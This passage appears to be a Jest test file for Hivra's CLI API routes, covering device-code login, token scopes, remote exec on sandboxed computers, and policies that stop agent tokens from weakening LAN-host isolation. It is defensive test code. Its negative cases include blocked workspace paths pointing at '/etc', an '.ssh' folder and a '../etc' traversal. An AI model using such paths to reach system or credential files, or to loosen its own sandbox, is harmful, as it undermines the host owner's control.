import { NextRequest } from "next/server";

const mockAuth = jest.fn();
const mockResolveHubUserId = jest.fn();
const mockCreateCliDeviceSession = jest.fn();
const mockApproveCliDeviceSession = jest.fn();
const mockPollCliDeviceSession = jest.fn();
const mockCreateCliExchangeCode = jest.fn();
const mockRedeemCliExchangeCode = jest.fn();
const mockListCliHubTokens = jest.fn();
const mockRevokeCliHubToken = jest.fn();
const mockIssueCliHubToken = jest.fn();
const mockListHermesInstancesForUser = jest.fn();
const mockListCustomServicesForUser = jest.fn();
const mockCreateCustomServiceForUser = jest.fn();
const mockUpdateCustomServiceForUser = jest.fn();
const mockDeleteCustomServiceForUser = jest.fn();
const mockListLanHostNodes = jest.fn();
const mockUpdateLanHostSettings = jest.fn();
const mockExecuteGvisor = jest.fn();
const mockObserveGvisor = jest.fn();
const mockMutateGvisor = jest.fn();
const mockLaunchAgent = jest.fn();
const mockFrom = jest.fn();

jest.mock("@clerk/nextjs/server", () => ({
  auth: (...args: unknown[]) => mockAuth(...args),
}));

jest.mock("@/lib/supabase", () => ({
  supabaseAdmin: {
    from: (...args: unknown[]) => mockFrom(...args),
  },
}));

jest.mock("@/lib/infrastructure/cli-auth", () => {
  const actual = jest.requireActual("@/lib/infrastructure/cli-auth");
  return {
    ...actual,
    resolveHubUserId: (...args: unknown[]) => mockResolveHubUserId(...args),
    createCliDeviceSession: (...args: unknown[]) => mockCreateCliDeviceSession(...args),
    approveCliDeviceSession: (...args: unknown[]) => mockApproveCliDeviceSession(...args),
    pollCliDeviceSession: (...args: unknown[]) => mockPollCliDeviceSession(...args),
    createCliExchangeCode: (...args: unknown[]) => mockCreateCliExchangeCode(...args),
    redeemCliExchangeCode: (...args: unknown[]) => mockRedeemCliExchangeCode(...args),
    listCliHubTokens: (...args: unknown[]) => mockListCliHubTokens(...args),
    revokeCliHubToken: (...args: unknown[]) => mockRevokeCliHubToken(...args),
    issueCliHubToken: (...args: unknown[]) => mockIssueCliHubToken(...args),
  };
});

jest.mock("@/lib/services/custom-services-service", () => {
  const actual = jest.requireActual("@/lib/services/custom-services-service");
  return {
    ...actual,
    listHermesInstancesForUser: (...args: unknown[]) => mockListHermesInstancesForUser(...args),
    listCustomServicesForUser: (...args: unknown[]) => mockListCustomServicesForUser(...args),
    createCustomServiceForUser: (...args: unknown[]) => mockCreateCustomServiceForUser(...args),
    updateCustomServiceForUser: (...args: unknown[]) => mockUpdateCustomServiceForUser(...args),
    deleteCustomServiceForUser: (...args: unknown[]) => mockDeleteCustomServiceForUser(...args),
  };
});

jest.mock("@/lib/infrastructure/lan-hosts", () => {
  const actual = jest.requireActual("@/lib/infrastructure/lan-hosts");
  return {
    ...actual,
    listLanHostNodes: (...args: unknown[]) => mockListLanHostNodes(...args),
    updateLanHostSettings: (...args: unknown[]) => mockUpdateLanHostSettings(...args),
  };
});

jest.mock("@/lib/hivra/gvisor-computer-service", () => {
  class MockGvisorComputerError extends Error {
    code: string;
    constructor(code: string, message: string) {
      super(message);
      this.code = code;
    }
  }
  return {
    GvisorComputerError: MockGvisorComputerError,
    executeGvisorComputerCommand: (...args: unknown[]) => mockExecuteGvisor(...args),
    observeGvisorComputer: (...args: unknown[]) => mockObserveGvisor(...args),
    mutateGvisorComputer: (...args: unknown[]) => mockMutateGvisor(...args),
  };
});

import { POST as postStart } from "../auth/start/route";
import { POST as postApprove } from "../auth/approve/route";
import { POST as postPoll } from "../auth/poll/route";
import { POST as postExchangeCode } from "../auth/exchange-code/route";
import { POST as postExchange } from "../auth/exchange/route";
jest.mock("@/lib/hivra/launch-agent", () => ({
  launchHivraAgentForUser: (...args: unknown[]) => mockLaunchAgent(...args),
}));

import { GET as getComputers, POST as postLaunchComputer } from "../computers/route";
import { GET as getComputerById, PATCH as patchComputerById, DELETE as deleteComputerById } from "../computers/[id]/route";
import { POST as postComputerExec } from "../computers/[id]/exec/route";
import { GET as getSessions, POST as postSession } from "../sessions/route";
import { DELETE as deleteSession } from "../sessions/[id]/route";
import { GET as getInstances } from "../instances/route";
import {
  GET as getCliCustomServices,
  POST as postCliCustomService,
} from "../instances/[id]/custom-services/route";
import {
  PATCH as patchCliCustomService,
  DELETE as deleteCliCustomService,
} from "../instances/[id]/custom-services/[serviceId]/route";
import { PATCH as patchLanHost } from "../../infrastructure/lan-hosts/[id]/route";
import { GvisorComputerError } from "@/lib/hivra/gvisor-computer-service";

describe("/api/cli/* routes", () => {
  beforeEach(() => {
    jest.clearAllMocks();
  });

  it("rejects browser Origin on non-browser /api/cli/auth/start and issues PKCE session for CLI", async () => {
    const browserReq = new NextRequest("https://hivra.cloud/api/cli/auth/start", {
      method: "POST",
      headers: { "content-type": "application/json", origin: "https://hivra.cloud" },
      body: JSON.stringify({ codeChallenge: "a".repeat(43) }),
    });
    expect((await postStart(browserReq)).status).toBe(403);

    mockCreateCliDeviceSession.mockResolvedValueOnce({
      deviceCode: "hvd_test_device_0123456789abcdef",
      userCode: "ABCD-2345",
      expiresAt: "2026-12-02T23:00:00.000Z",
      intervalSeconds: 2,
      label: "T3 Code",
    });
    const cliReq = new NextRequest("https://hivra.cloud/api/cli/auth/start", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ codeChallenge: "a".repeat(43), label: "T3 Code" }),
    });
    const res = await postStart(cliReq);
    expect(res.status).toBe(200);
    const body = await res.json();
    expect(body.data.userCode).toBe("ABCD-2345");
    expect(body.data.verificationUrl).toBe("https://hivra.cloud/dashboard/cli-auth?code=ABCD-2345");
  });

  it("approves device code for signed-in same-origin browser and polls to mint token", async () => {
    mockAuth.mockResolvedValueOnce({ userId: "user_1" });
    mockApproveCliDeviceSession.mockResolvedValueOnce({ ok: true, label: "T3 Code", userCode: "ABCD-2345" });

    const approveReq = new NextRequest("https://hivra.cloud/api/cli/auth/approve", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        origin: "https://hivra.cloud",
        "sec-fetch-site": "same-origin",
      },
      body: JSON.stringify({ userCode: "ABCD-2345" }),
    });
    const approveRes = await postApprove(approveReq);
    expect(approveRes.status).toBe(200);

    mockPollCliDeviceSession.mockResolvedValueOnce({
      status: "approved",
      token: "hvu_issued_token_12345",
      label: "T3 Code",
      scopes: ["computers:exec"],
    });
    const pollReq = new NextRequest("https://hivra.cloud/api/cli/auth/poll", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ deviceCode: "hvd_test_device_0123456789abcdef", codeVerifier: "b".repeat(43) }),
    });
    const pollRes = await postPoll(pollReq);
    expect(pollRes.status).toBe(200);
    expect((await pollRes.json()).data.token).toBe("hvu_issued_token_12345");
  });

  it("mints 1-click exchange code with hivra://agents/connect deep link and redeems via non-browser exchange", async () => {
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "session" });
    mockCreateCliExchangeCode.mockResolvedValueOnce({
      code: "hvx_exchange_code_0123456789abcdef",
      expiresAt: "2026-12-02T23:05:00.000Z",
      label: "Coding Agents",
    });

    const createReq = new NextRequest("https://hivra.cloud/api/cli/auth/exchange-code", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        origin: "https://hivra.cloud",
        "sec-fetch-site": "same-origin",
      },
      body: JSON.stringify({ label: "Coding Agents" }),
    });
    const createRes = await postExchangeCode(createReq);
    expect(createRes.status).toBe(200);
    const createdBody = await createRes.json();
    expect(createdBody.data.deepLinkUrl).toContain("hivra://agents/connect?hub=");
    expect(createdBody.data.code).toBe("hvx_exchange_code_0123456789abcdef");

    mockRedeemCliExchangeCode.mockResolvedValueOnce({
      ok: true,
      token: "hvu_from_exchange_12345",
      label: "Hivra Mac App",
      scopes: ["computers:exec"],
    });
    const redeemReq = new NextRequest("https://hivra.cloud/api/cli/auth/exchange", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ code: "hvx_exchange_code_0123456789abcdef", label: "Hivra Mac App" }),
    });
    const redeemRes = await postExchange(redeemReq);
    expect(redeemRes.status).toBe(200);
    expect((await redeemRes.json()).data.token).toBe("hvu_from_exchange_12345");
  });

  it("lists both cloud computers and lanHosts on GET /api/cli/computers", async () => {
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:read", "hosts:read", "computers:exec", "computers:launch", "computers:manage"] });
    const chain: Record<string, jest.Mock> = {};
    for (const m of ["select", "eq", "neq", "order"]) chain[m] = jest.fn(() => chain);
    chain.limit = jest.fn().mockResolvedValue({
      data: [
        {
          id: "00000000-0000-4000-8000-000000000061",
          name: "Cloud Box",
          status: "running",
          type: "gvisor",
          computer_substrate: "gvisor",
          deployment_mode: "managed",
          gvisor_sandbox_id: "sbx-1",
          cpu: 2,
          ram: 4,
          created_at: "2026-12-02T00:00:00.000Z",
        },
      ],
      error: null,
    });
    mockFrom.mockReturnValueOnce(chain);
    mockListLanHostNodes.mockResolvedValueOnce([
      { id: "00000000-0000-4000-8000-000000000062", name: "Spare Laptop", status: "online" },
    ]);

    const res = await getComputers(new NextRequest("https://hivra.cloud/api/cli/computers"));
    expect(res.status).toBe(200);
    const body = await res.json();
    expect(body.data.computers).toHaveLength(1);
    expect(body.data.computers[0].execSupported).toBe(true);
    expect(body.data.lanHosts).toHaveLength(1);
  });

  it("executes argv or shell command on POST /api/cli/computers/[id]/exec and maps errors", async () => {
    mockResolveHubUserId.mockResolvedValueOnce(null);
    const unauth = await postComputerExec(
      new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000061/exec", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ command: "uname -a" }),
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000061" }) },
    );
    expect(unauth.status).toBe(401);

    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:read", "hosts:read", "computers:exec", "computers:launch", "computers:manage"] });
    mockExecuteGvisor.mockResolvedValueOnce({ exitCode: 0, stdout: "Linux\n", stderr: "" });
    const cmdReq = new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000061/exec", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        authorization: "Bearer hvu_test_secret",
      },
      body: JSON.stringify({ command: "uname -s" }),
    });
    const okRes = await postComputerExec(cmdReq, {
      params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000061" }),
    });
    expect(okRes.status).toBe(200);
    expect(mockExecuteGvisor).toHaveBeenCalledWith(
      "user_1",
      "00000000-0000-4000-8000-000000000061",
      ["/bin/sh", "-lc", "uname -s"],
    );

    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:read", "hosts:read", "computers:exec", "computers:launch", "computers:manage"] });
    mockExecuteGvisor.mockRejectedValueOnce(new GvisorComputerError("not_found", "Computer not found."));
    const notFoundReq = new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000099/exec", {
      method: "POST",
      headers: {
        "content-type": "application/json",
        "x-hivra-token": "hvu_test_secret",
      },
      body: JSON.stringify({ argv: ["ls", "-la"] }),
    });
    const nfRes = await postComputerExec(notFoundReq, {
      params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000099" }),
    });
    expect(nfRes.status).toBe(404);
  });

  it("enforces token scopes and supports POST launch + GET/PATCH/DELETE /api/cli/computers/[id]", async () => {
    // Missing computers:launch scope -> 403
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:read"] });
    const denied = await postLaunchComputer(
      new NextRequest("https://hivra.cloud/api/cli/computers", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_readonly" },
        body: JSON.stringify({ name: "box-1", cpu: 2, ram: 4 }),
      }),
    );
    expect(denied.status).toBe(403);

    // Valid launch delegates to launchHivraAgentForUser with linux-terminal profile
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:launch"] });
    mockLaunchAgent.mockResolvedValueOnce(
      new Response(JSON.stringify({ success: true, data: { id: "00000000-0000-4000-8000-000000000077", name: "box-1" } }), { status: 201 }),
    );
    const launched = await postLaunchComputer(
      new NextRequest("https://hivra.cloud/api/cli/computers", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_launch" },
        body: JSON.stringify({ name: "box-1", cpu: 2, ram: 4 }),
      }),
    );
    expect(launched.status).toBe(201);
    expect(mockLaunchAgent).toHaveBeenCalledWith(
      "user_1",
      expect.objectContaining({ type: "linux-terminal", name: "box-1", cpu: 2, ram: 4, computerProfile: "linux-terminal" }),
    );

    // Inspect computer by id
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:read"] });
    const inspectChain: Record<string, jest.Mock> = {};
    for (const m of ["select", "eq", "neq"]) inspectChain[m] = jest.fn(() => inspectChain);
    inspectChain.maybeSingle = jest.fn().mockResolvedValue({
      data: {
        id: "00000000-0000-4000-8000-000000000077",
        name: "box-1",
        status: "running",
        type: "linux-terminal",
        computer_substrate: "gvisor",
        deployment_mode: "hivra-managed",
        gvisor_sandbox_id: "sbx-77",
        cpu: 2,
        ram: 4,
        created_at: "2026-12-02T00:00:00.000Z",
      },
      error: null,
    });
    mockFrom.mockReturnValueOnce(inspectChain);
    mockObserveGvisor.mockResolvedValueOnce({ running: true });
    const inspected = await getComputerById(
      new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000077"),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000077" }) },
    );
    expect(inspected.status).toBe(200);
    expect((await inspected.json()).data.observation).toEqual({ running: true });

    // Stop via PATCH and delete via DELETE — internal columns must be stripped
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:manage"] });
    mockMutateGvisor.mockResolvedValueOnce({
      id: "00000000-0000-4000-8000-000000000077",
      status: "stopped",
      proxmox_host: "internal-node",
      llm_api_key_encrypted: "enc-secret",
    });
    const stopped = await patchComputerById(
      new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000077", {
        method: "PATCH",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_manage" },
        body: JSON.stringify({ action: "stop" }),
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000077" }) },
    );
    expect(stopped.status).toBe(200);
    const stoppedBody = await stopped.json();
    expect(stoppedBody.data.result.proxmox_host).toBeUndefined();
    expect(stoppedBody.data.result.llm_api_key_encrypted).toBeUndefined();

    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:manage"] });
    mockMutateGvisor.mockResolvedValueOnce({
      id: "00000000-0000-4000-8000-000000000077",
      status: "deleted",
      proxmox_host: "internal-node",
    });
    const deleted = await deleteComputerById(
      new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000077", {
        method: "DELETE",
        headers: { authorization: "Bearer hvu_manage" },
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000077" }) },
    );
    expect(deleted.status).toBe(200);

    // Invalid UUID rejected with 400
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "cli_token", scopes: ["computers:read"] });
    const badId = await getComputerById(
      new NextRequest("https://hivra.cloud/api/cli/computers/not-a-uuid"),
      { params: Promise.resolve({ id: "not-a-uuid" }) },
    );
    expect(badId.status).toBe(400);
  });

  it("lists and revokes connected coding-agent keys on /api/cli/sessions", async () => {
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "session" });
    mockListCliHubTokens.mockResolvedValueOnce([
      {
        id: "00000000-0000-4000-8000-000000000088",
        label: "T3 Code",
        scopes: ["computers:read", "computers:exec"],
        lastUsedAt: null,
        createdAt: "2026-12-02T00:00:00.000Z",
      },
    ]);
    const listRes = await getSessions(new NextRequest("https://hivra.cloud/api/cli/sessions"));
    expect(listRes.status).toBe(200);
    expect((await listRes.json()).data.sessions).toHaveLength(1);

    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "session" });
    mockRevokeCliHubToken.mockResolvedValueOnce(true);
    const delRes = await deleteSession(
      new NextRequest("https://hivra.cloud/api/cli/sessions/00000000-0000-4000-8000-000000000088", {
        method: "DELETE",
        headers: { origin: "https://hivra.cloud", "sec-fetch-site": "same-origin" },
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000088" }) },
    );
    expect(delRes.status).toBe(200);
    expect((await delRes.json()).data.revoked).toBe(true);

    // Token without hosts:read or computers:read gets 403 on GET /api/cli/sessions
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      tokenId: "00000000-0000-4000-8000-000000000088",
      scopes: ["computers:exec"],
    });
    const noScopeSessions = await getSessions(new NextRequest("https://hivra.cloud/api/cli/sessions"));
    expect(noScopeSessions.status).toBe(403);

    // cli_token cannot revoke a DIFFERENT key (403), only itself (200)
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      tokenId: "00000000-0000-4000-8000-000000000011",
      scopes: ["hosts:write"],
    });
    const otherRevoke = await deleteSession(
      new NextRequest("https://hivra.cloud/api/cli/sessions/00000000-0000-4000-8000-000000000088", {
        method: "DELETE",
        headers: { authorization: "Bearer hvu_other" },
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000088" }) },
    );
    expect(otherRevoke.status).toBe(403);

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      tokenId: "00000000-0000-4000-8000-000000000088",
      scopes: ["hosts:write"],
    });
    mockRevokeCliHubToken.mockResolvedValueOnce(true);
    const selfRevoke = await deleteSession(
      new NextRequest("https://hivra.cloud/api/cli/sessions/00000000-0000-4000-8000-000000000088", {
        method: "DELETE",
        headers: { authorization: "Bearer hvu_self" },
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000088" }) },
    );
    expect(selfRevoke.status).toBe(200);
  });

  it("mints personal agent keys only from browser sessions on POST /api/cli/sessions and rejects invalid scopes", async () => {
    // CLI token cannot mint another CLI token -> 403
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage", "hosts:write"],
    });
    const cliMintRes = await postSession(
      new NextRequest("https://hivra.cloud/api/cli/sessions", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({ label: "Escalated" }),
      }),
    );
    expect(cliMintRes.status).toBe(403);

    // Wildcard scope rejected with 400
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "session" });
    const badScopeRes = await postSession(
      new NextRequest("https://hivra.cloud/api/cli/sessions", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          origin: "https://hivra.cloud",
          "sec-fetch-site": "same-origin",
        },
        body: JSON.stringify({ label: "Bad", scopes: ["*"] }),
      }),
    );
    expect(badScopeRes.status).toBe(400);

    // Valid same-origin session mints key and returns mcpUrl
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "session" });
    mockIssueCliHubToken.mockResolvedValueOnce({
      id: "00000000-0000-4000-8000-000000000055",
      label: "MacBook Claude",
      token: "hvu_" + "a".repeat(64),
      scopes: ["computers:read", "computers:manage"],
      createdAt: "2026-12-04T00:00:00.000Z",
    });
    const createdRes = await postSession(
      new NextRequest("https://hivra.cloud/api/cli/sessions", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          origin: "https://hivra.cloud",
          "sec-fetch-site": "same-origin",
        },
        body: JSON.stringify({
          label: "MacBook Claude",
          scopes: ["computers:read", "computers:manage"],
        }),
      }),
    );
    expect(createdRes.status).toBe(201);
    expect(createdRes.headers.get("cache-control")).toBe("no-store");
    const createdBody = await createdRes.json();
    expect(createdBody.data.token).toBe("hvu_" + "a".repeat(64));
    expect(createdBody.data.mcpUrl).toBe("https://hivra.cloud/api/cli/mcp");
  });

  it("supports /api/cli/instances and /api/cli/instances/[id]/custom-services CRUD with scope enforcement", async () => {
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:read"],
    });
    mockListHermesInstancesForUser.mockResolvedValueOnce({
      ok: true,
      data: {
        instances: [{ id: "inst-1", name: "Pro Hermes", status: "running", customServicesCount: 0 }],
        eligibleForCustomServices: true,
        tier: "pro",
      },
    });
    const listInst = await getInstances(new NextRequest("https://hivra.cloud/api/cli/instances"));
    expect(listInst.status).toBe(200);
    expect((await listInst.json()).data.instances).toHaveLength(1);

    // Read-only token cannot create a custom service -> 403
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:read"],
    });
    const deniedCreate = await postCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({ name: "Tasks", slug: "tasks", port: 8100 }),
      }),
      { params: Promise.resolve({ id: "inst-1" }) },
    );
    expect(deniedCreate.status).toBe(403);

    // GET custom services with probe=1
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:read"],
    });
    mockListCustomServicesForUser.mockResolvedValueOnce({
      ok: true,
      data: { eligible: true, services: [] },
    });
    const listSvc = await getCliCustomServices(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services?probe=1"),
      { params: Promise.resolve({ id: "inst-1" }) },
    );
    expect(listSvc.status).toBe(200);
    expect(mockListCustomServicesForUser).toHaveBeenCalledWith("user_1", "inst-1", {
      probe: true,
      allowNameLookup: true,
    });

    // POST create with computers:manage
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage"],
    });
    mockCreateCustomServiceForUser.mockResolvedValueOnce({
      ok: true,
      data: {
        service: { id: "svc-1", slug: "tasks", name: "Tasks", port: 8100 },
        authToken: "hsvc_" + "a".repeat(64),
        endpointUrl: "https://pro.hermesos.cloud/services/tasks",
      },
    });
    const createdSvc = await postCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({
          name: "Tasks",
          slug: "tasks",
          port: 8100,
          scaffoldStarter: "python-sqlite",
        }),
      }),
      { params: Promise.resolve({ id: "inst-1" }) },
    );
    expect(createdSvc.status).toBe(201);

    // PATCH restart & DELETE
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage"],
    });
    mockUpdateCustomServiceForUser.mockResolvedValueOnce({
      ok: true,
      data: { restarted: true },
    });
    const patchedSvc = await patchCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services/tasks", {
        method: "PATCH",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({ restart: true }),
      }),
      { params: Promise.resolve({ id: "inst-1", serviceId: "tasks" }) },
    );
    expect(patchedSvc.status).toBe(200);

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage"],
    });
    mockDeleteCustomServiceForUser.mockResolvedValueOnce({
      ok: true,
      data: { deletedId: "svc-1", deletedSlug: "tasks" },
    });
    const deletedSvc = await deleteCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services/tasks", {
        method: "DELETE",
        headers: { authorization: "Bearer hvu_" + "a".repeat(64) },
      }),
      { params: Promise.resolve({ id: "inst-1", serviceId: "tasks" }) },
    );
    expect(deletedSvc.status).toBe(200);
  });

  it("blocks cli_token from self-unpausing agents or weakening isolation on PATCH /api/infrastructure/lan-hosts/[id]", async () => {
    const { LanHostConcurrencyError, LanHostPolicyViolationError } = jest.requireActual("@/lib/infrastructure/lan-host-policy");
    const hostId = "00000000-0000-4000-8000-000000000091";
    const statelessWeakeningPayloads = [
      { allowAgents: true },
      { allowRemoteCommands: true },
      { allowScreenStream: true },
      { lanDiscoverable: true },
      { agentIsolationMode: "host" },
      { agentEgressPolicy: "lan-allowed" },
      { workspaceRoot: "/etc" },
    ];
    for (const payload of statelessWeakeningPayloads) {
      mockResolveHubUserId.mockResolvedValueOnce({
        userId: "user_1",
        authMethod: "cli_token",
        scopes: ["hosts:write"],
      });
      const res = await patchLanHost(
        new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
          method: "PATCH",
          headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
          body: JSON.stringify(payload),
        }),
        { params: Promise.resolve({ id: hostId }) },
      );
      expect(res.status).toBe(403);
    }

    for (const statefulWeakening of [{ maxAgentCpu: 8 }, { maxAgentMemoryGb: 16 }]) {
      mockResolveHubUserId.mockResolvedValueOnce({
        userId: "user_1",
        authMethod: "cli_token",
        scopes: ["hosts:write"],
      });
      mockUpdateLanHostSettings.mockRejectedValueOnce(new LanHostPolicyViolationError("Cannot raise host cap."));
      const res = await patchLanHost(
        new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
          method: "PATCH",
          headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
          body: JSON.stringify(statefulWeakening),
        }),
        { params: Promise.resolve({ id: hostId }) },
      );
      expect(res.status).toBe(403);
    }

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["hosts:write"],
    });
    mockUpdateLanHostSettings.mockRejectedValueOnce(new LanHostConcurrencyError());
    const conflictRes = await patchLanHost(
      new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
        method: "PATCH",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
        body: JSON.stringify({ agentIsolationMode: "docker-subnet" }),
      }),
      { params: Promise.resolve({ id: hostId }) },
    );
    expect(conflictRes.status).toBe(409);

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["hosts:write"],
    });
    mockUpdateLanHostSettings.mockResolvedValueOnce({ id: hostId, settings: { maxAgentCpu: 4 } });
    const tightenHighCapRes = await patchLanHost(
      new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
        method: "PATCH",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
        body: JSON.stringify({ maxAgentCpu: 4 }),
      }),
      { params: Promise.resolve({ id: hostId }) },
    );
    expect(tightenHighCapRes.status).toBe(200);

    // Tightening policy (pausing agents) is still allowed for cli_token
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["hosts:write"],
    });
    mockUpdateLanHostSettings.mockResolvedValueOnce({ id: hostId, settings: { allowAgents: false } });
    const pauseRes = await patchLanHost(
      new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
        method: "PATCH",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
        body: JSON.stringify({ allowAgents: false }),
      }),
      { params: Promise.resolve({ id: hostId }) },
    );
    expect(pauseRes.status).toBe(200);

    for (const hardeningPayload of [
      {
        agentIsolationMode: "docker-subnet",
        agentEgressPolicy: "internet-no-lan",
        workspaceRoot: "/home/spare/.hivra/workspaces",
        maxAgentCpu: 2,
        maxAgentMemoryGb: 4,
      },
      { workspaceRoot: "~/.hivra/workspaces", maxAgentCpu: 1, maxAgentMemoryGb: 2 },
    ]) {
      mockResolveHubUserId.mockResolvedValueOnce({
        userId: "user_1",
        authMethod: "cli_token",
        scopes: ["hosts:write"],
      });
      mockUpdateLanHostSettings.mockResolvedValueOnce({ id: hostId, settings: hardeningPayload });
      const hardenRes = await patchLanHost(
        new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
          method: "PATCH",
          headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
          body: JSON.stringify(hardeningPayload),
        }),
        { params: Promise.resolve({ id: hostId }) },
      );
      expect(hardenRes.status).toBe(200);
    }

    for (const badWorkspace of ["", "/Users/example", "/Users/example/../etc", "/home/spare/.ssh"]) {
      mockResolveHubUserId.mockResolvedValueOnce({
        userId: "user_1",
        authMethod: "cli_token",
        scopes: ["hosts:write"],
      });
      const badRes = await patchLanHost(
        new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
          method: "PATCH",
          headers: { "content-type": "application/json", authorization: "Bearer hvu_agent_key" },
          body: JSON.stringify({ workspaceRoot: badWorkspace }),
        }),
        { params: Promise.resolve({ id: hostId }) },
      );
      expect(badRes.status).toBe(403);
    }

    // Dashboard session CAN resume agents
    mockResolveHubUserId.mockResolvedValueOnce({ userId: "user_1", authMethod: "session" });
    mockUpdateLanHostSettings.mockResolvedValueOnce({ id: hostId, settings: { allowAgents: true } });
    const resumeRes = await patchLanHost(
      new NextRequest(`https://hivra.cloud/api/infrastructure/lan-hosts/${hostId}`, {
        method: "PATCH",
        headers: {
          "content-type": "application/json",
          origin: "https://hivra.cloud",
          "sec-fetch-site": "same-origin",
        },
        body: JSON.stringify({ allowAgents: true }),
      }),
      { params: Promise.resolve({ id: hostId }) },
    );
    expect(resumeRes.status).toBe(200);
  });

  it("blocks cli_token scope escalation on POST /api/cli/auth/exchange-code (session required)", async () => {
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
